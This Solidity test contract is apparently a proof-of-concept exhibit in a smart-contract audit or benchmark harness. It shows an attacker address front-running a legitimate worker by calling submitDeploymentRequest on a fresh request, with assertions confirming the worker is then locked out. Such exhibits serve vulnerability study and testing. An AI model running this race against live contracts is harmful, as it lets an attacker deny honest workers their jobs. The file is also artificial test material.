// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L11_r1 is ExhibitHarness {
    address constant USER = address(0x1234);
    address constant LEGIT_WORKER = address(0xCAFE);
    address constant ATTACKER = address(0xBEEF);

    function _makeRequest(bytes32 pid) internal returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function _claimData(bytes32 pid, bytes32 req) internal pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Probe before: legitimate worker claims a fresh request successfully.
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _makeRequest(pid1);
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), _claimData(pid1, req1));

        // Attack: attacker races and claims a second fresh request first.
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _makeRequest(pid2);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe after: legitimate worker can no longer claim that fresh request.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), _claimData(pid2, req2));

        assertTrue(okBefore, "legitimate claim should succeed before attack");
        assertFalse(okAfter, "legitimate claim should be blocked after attacker wins race");
    }
}
